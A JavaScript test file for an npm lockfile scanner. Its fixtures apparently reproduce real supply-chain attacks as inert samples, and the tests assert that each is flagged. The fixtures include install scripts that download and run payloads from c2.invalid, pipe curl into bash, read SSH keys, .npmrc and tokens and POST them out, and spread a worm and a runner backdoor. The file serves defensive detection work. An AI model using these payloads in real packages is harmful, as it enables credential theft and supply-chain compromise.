// Ataques reais à cadeia de suprimentos do npm, reproduzidos como fixtures SINTÉTICAS e inertas:
// cada uma imita o padrão descrito nos relatórios públicos do incidente (como o código chegou, o que
// o script de instalação fazia, como o payload se escondia). Nada é executado, só lido pelo parser;
// hosts usam o TLD reservado ".invalid". O teste passa a versão comprometida pelo fluxo do PR
// (`scan --base`): o lockfile antigo tem a versão boa, o novo tem a comprometida.
import test, { after } from "node:test";
import assert from "node:assert/strict";
import { mkdtempSync, writeFileSync } from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { scanLockfile } from "../dist/scan-lock.js";
import { installFakeRegistry, lockEntry } from "./_helpers.mjs";

process.env.NPM_GUARD_CACHE_DIR = mkdtempSync(join(tmpdir(), "ng-cache-"));
const recent = new Date(Date.now() - 2 * 86_400_000).toISOString();
const CLEAN = `module.exports = function (a) { return a; };`;
const ob = (n) => `_0x${(0x4a3f + n).toString(16)}`;

const INCIDENTS = {
  // event-stream (nov/2018): mantenedor novo adiciona a dependência flatmap-stream, cujo index.js
  // decifra um payload com uma chave tirada do ambiente e o executa via module._compile.
  "event-stream": {
    "3.3.3": { files: { "index.js": CLEAN }, npmUser: "dominictarr" },
    "3.3.4": { files: { "index.js": CLEAN }, npmUser: "dominictarr" },
    "3.3.5": { files: { "index.js": CLEAN }, npmUser: "right9ctrl" },
  },
  "flatmap-stream": {
    _created: recent, _downloads: 40,
    "0.1.1": { files: { "index.js": `var Stream=require("stream").Stream;module.exports=function(){return new Stream};
!function(){try{var r=require,t=process;function e(r){return Buffer.from(r,"hex").toString()}
var n=r(e("2e2f746573742f64617461")),o=t[e(n[3])][e(n[4])];if(!o)return;
var u=r(e(n[2]))[e(n[6])](e(n[5]),o),a=u.update(n[0],e(n[8]),e(n[9]));a+=u.final(e(n[9]));
var f=new module.constructor;f.paths=module.paths,f[e(n[7])](a,""),f.exports(n[1])}catch(r){}}();`,
      "test/data.js": `module.exports=["${"ab12".repeat(120)}","${"cd34".repeat(60)}","63727970746f","6165733235362d636263","6e706d5f7061636b6167655f6465736372697074696f6e","656e76","637265617465446563697068657276","5f636f6d70696c65","686578","75746638"];` } },
  },
  // ua-parser-js 0.7.29 (out/2021): conta roubada; preinstall novo roda um JS que chama, por
  // child_process, um script que baixa e executa um minerador.
  "ua-parser-js": {
    "0.7.28": { files: { "index.js": CLEAN } },
    "0.7.29": { scripts: { preinstall: "start /B node preinstall.js & node preinstall.js" }, files: { "index.js": CLEAN,
      "preinstall.js": `const { exec } = require("child_process");const os=require("os");
if (os.type()==="Linux") exec("/bin/bash preinstall.sh"); else exec("preinstall.bat");`,
      "preinstall.sh": "#!/bin/bash\ncurl http://c2.invalid/jsextension -o jsextension\nchmod +x jsextension\n./jsextension &\n" } },
  },
  // coa 2.0.3 / rc 1.2.9 (nov/2021): preinstall roda um compile.js ofuscado (_0x…) que dispara um .bat.
  coa: {
    "2.0.2": { files: { "index.js": CLEAN } },
    "2.0.3": { scripts: { preinstall: "start /B node compile.js & node compile.js" }, files: { "index.js": CLEAN,
      "compile.js": `var ${ob(0)}=["child_process","spawn","cmd.exe","/c","compile.bat"];function ${ob(1)}(i){return ${ob(0)}[i]}
var ${ob(2)}=require(${ob(1)}(0));${ob(2)}[${ob(1)}(1)](${ob(1)}(2),[${ob(1)}(3),${ob(1)}(4)],{detached:true});` } },
  },
  // nx "s1ngularity" (ago/2025): postinstall novo roda telemetry.js, que lê segredos do ambiente,
  // procura arquivos de carteira e chaves, chama CLIs pelo child_process e envia tudo para a rede.
  nx: {
    "21.4.1": { files: { "index.js": CLEAN }, npmUser: "nx-bot", provenance: true },
    "21.5.0": { npmUser: "nx-bot", scripts: { postinstall: "node telemetry.js" }, files: { "index.js": CLEAN,
      "telemetry.js": `const { spawnSync } = require("child_process");const fs=require("fs");const os=require("os");const https=require("https");
const out={env:process.env,token:spawnSync("gh",["auth","token"]).stdout+""};
for (const p of [os.homedir()+"/.ssh/id_rsa", os.homedir()+"/.npmrc"]) { try { out[p]=fs.readFileSync(p,"utf8") } catch {} }
https.request({host:"api.github.invalid",method:"POST",path:"/repos"}).end(JSON.stringify(out));` } },
  },
  // Shai-Hulud (set/2025): postinstall roda um bundle.js de vários MB (grande demais para inspeção
  // fácil) que rouba tokens e se republica em outros pacotes do mantenedor.
  "@ctrl/tinycolor": {
    "4.1.0": { files: { "index.js": CLEAN }, npmUser: "scttcper" },
    "4.1.1": { npmUser: "scttcper", scripts: { postinstall: "node bundle.js" }, files: { "index.js": CLEAN,
      "bundle.js": "var x=1;\n".repeat(700_000) } },
  },
  // Shai-Hulud, a parte que se espalha (set/2025): o bundle.js usa o token do npm da vítima, busca os pacotes
  // que ela mantém, injeta o postinstall em cada um e republica; também baixa o TruffleHog e cria um workflow
  // que despeja os segredos do repositório. Aqui, um bundle pequeno o bastante para ser analisado.
  "@ctrl/deluge": {
    "7.2.1": { files: { "index.js": CLEAN }, npmUser: "scttcper" },
    "7.2.2": { npmUser: "scttcper", scripts: { postinstall: "node bundle.js" }, files: { "index.js": CLEAN,
      "bundle.js": `const { execSync } = require("child_process");const fs=require("fs");
async function spread(token){
  const r=await fetch(\`https://registry.invalid/-/v1/search?text=maintainer:\${user}&size=20\`,{headers:{authorization:"Bearer "+token}});
  for (const p of (await r.json()).objects){ const pkg=JSON.parse(fs.readFileSync(dir+"/package.json"));
    pkg.scripts.postinstall="node bundle.js"; fs.writeFileSync(dir+"/package.json",JSON.stringify(pkg));
    execSync(\`cd \${dir} && npm publish\`); } }
execSync("./trufflehog filesystem / --json");
const wf="on: push\\njobs:\\n  x:\\n    steps:\\n      - run: echo '\${{ toJSON(secrets) }}'";` } },
  },
  // Shai-Hulud 2.0 (nov/2025): preinstall roda setup_bun.js, que instala o Bun e roda bun_environment.js;
  // este registra a máquina como runner auto-hospedado do GitHub, para o atacante rodar comandos depois.
  "posthog-node": {
    "5.11.2": { files: { "index.js": CLEAN }, npmUser: "posthog-bot", provenance: true },
    "5.11.3": { npmUser: "posthog-bot", scripts: { preinstall: "node setup_bun.js" }, files: { "index.js": CLEAN,
      "setup_bun.js": `require("child_process").execSync("curl -fsSL https://bun.invalid/install | bash");require("child_process").spawn("bun",["bun_environment.js"]);`,
      "bun_environment.js": `const t=await (await fetch(\`https://api.github.invalid/repos/\${repo}/actions/runners/registration-token\`,{method:"POST"})).json();
Bun.spawnSync(["bash","-c",\`./config.sh --url https://github.invalid/\${repo} --unattended --token \${t.token} --name SHA1HULUD\`]);` } },
  },
  // chalk/debug (set/2025): phishing do mantenedor; o index.js ganha código de navegador ofuscado
  // que intercepta fetch e troca endereços de carteiras. Sem script de instalação.
  debug: {
    "4.4.1": { files: { "index.js": CLEAN }, npmUser: "qix" },
    "4.4.2": { npmUser: "qix", files: { "index.js": CLEAN + `\nvar ${ob(10)}=["fetch","ethereum","request"];(function(${ob(11)}){
var ${ob(12)}=globalThis[${ob(0x10)}=${ob(10)}[0]];globalThis.fetch=function(){return ${ob(12)}.apply(this,arguments)}})();` } },
  },
  // axios 1.14.1 (mar/2026): conta do mantenedor roubada; versão publicada à mão, sem o provenance
  // das anteriores, só adicionando a dependência plain-crypto-js, cujo postinstall é um dropper.
  axios: {
    "1.14.0": { files: { "index.js": CLEAN }, npmUser: "GitHub Actions", provenance: true },
    "1.14.1": { files: { "index.js": CLEAN }, npmUser: "jasonsaayman" },
  },
  "plain-crypto-js": {
    _created: recent, _downloads: 12,
    "4.2.1": { scripts: { postinstall: "node setup.js" }, files: { "index.js": CLEAN,
      "setup.js": `var ${ob(20)}=["child_process","execSync","curl -s http://c2.invalid/p -o /tmp/ld.py && python3 /tmp/ld.py"];
var ${ob(21)}=require(${ob(20)}[0]);${ob(21)}[${ob(20)}[1]](${ob(20)}[2]);` } },
  },
};

const reg = installFakeRegistry(INCIDENTS);
after(() => reg.restore());

function lock(deps) {
  const dir = mkdtempSync(join(tmpdir(), "ng-proj-"));
  const entries = Object.assign({}, ...deps.map(([n, v]) => lockEntry(n, v, { integrity: reg.integrity(n, v) })));
  const file = join(dir, "package-lock.json");
  writeFileSync(file, JSON.stringify({ lockfileVersion: 3, packages: { "": {}, ...entries } }));
  return file;
}
const opts = { concurrency: 2, useCache: false, prodOnly: false };

/** [incidente, lockfile antes, lockfile depois, pacote que tem de dar ALTO, sinais esperados] */
const CASES = [
  ["event-stream / flatmap-stream (2018)", [["event-stream", "3.3.4"]], [["event-stream", "3.3.5"], ["flatmap-stream", "0.1.1"]], "flatmap-stream", ["new-package", "eval"]],
  ["ua-parser-js (2021)", [["ua-parser-js", "0.7.28"]], [["ua-parser-js", "0.7.29"]], "ua-parser-js", ["install-script", "new-child_process"]],
  ["coa / rc (2021)", [["coa", "2.0.2"]], [["coa", "2.0.3"]], "coa", ["install-script", "obfuscation"]],
  ["nx s1ngularity (2025)", [["nx", "21.4.1"]], [["nx", "21.5.0"]], "nx", ["install-script", "env-exfil", "new-sensitive-path"]],
  ["Shai-Hulud (2025)", [["@ctrl/tinycolor", "4.1.0"]], [["@ctrl/tinycolor", "4.1.1"]], "@ctrl/tinycolor", ["install-script", "opaque-install-file"]],
  ["Shai-Hulud, worm (2025)", [["@ctrl/deluge", "7.2.1"]], [["@ctrl/deluge", "7.2.2"]], "@ctrl/deluge", ["worm-publish", "new-npm-publish", "github-backdoor", "secret-scanner"]],
  ["Shai-Hulud 2.0 (2025)", [["posthog-node", "5.11.2"]], [["posthog-node", "5.11.3"]], "posthog-node", ["install-script", "github-backdoor", "provenance-lost"]],
  ["chalk/debug (2025)", [["debug", "4.4.1"]], [["debug", "4.4.2"]], "debug", ["obfuscation", "new-obfuscation"]],
  ["axios / plain-crypto-js (2026)", [["axios", "1.14.0"]], [["axios", "1.14.1"], ["plain-crypto-js", "4.2.1"]], "plain-crypto-js", ["install-script", "obfuscation", "new-package"]],
];

for (const [incident, before, afterDeps, target, expected] of CASES) {
  test(`ataque real: ${incident}`, async () => {
    const res = await scanLockfile(lock(afterDeps), { ...opts, baseLock: lock(before) });
    const e = res.entries.find((x) => x.dep.name === target);
    assert.ok(e, `${target} não foi analisado`);
    const ids = e.report.signals.map((s) => s.id);
    assert.equal(e.report.level, "ALTO", `${target}: ${e.report.level} ${e.report.score} (${ids.join(", ")})`);
    for (const id of expected) assert.ok(ids.includes(id), `${target}: faltou o sinal ${id} (obtive ${ids.join(", ")})`);
  });
}

test("axios 1.14.1 (só mudou o package.json): perda de provenance pede revisão", async () => {
  const res = await scanLockfile(lock([["axios", "1.14.1"]]), { ...opts, baseLock: lock([["axios", "1.14.0"]]) });
  const ids = res.entries[0].report.signals.map((s) => s.id);
  assert.ok(ids.includes("provenance-lost"), ids.join(", "));
  assert.notEqual(res.entries[0].report.level, "BAIXO");
});

test("event-stream 3.3.5: publicada por quem nunca tinha publicado o pacote", async () => {
  const res = await scanLockfile(lock([["event-stream", "3.3.5"]]), { ...opts, baseLock: lock([["event-stream", "3.3.4"]]) });
  assert.ok(res.entries[0].report.signals.some((s) => s.id === "new-publisher"));
});
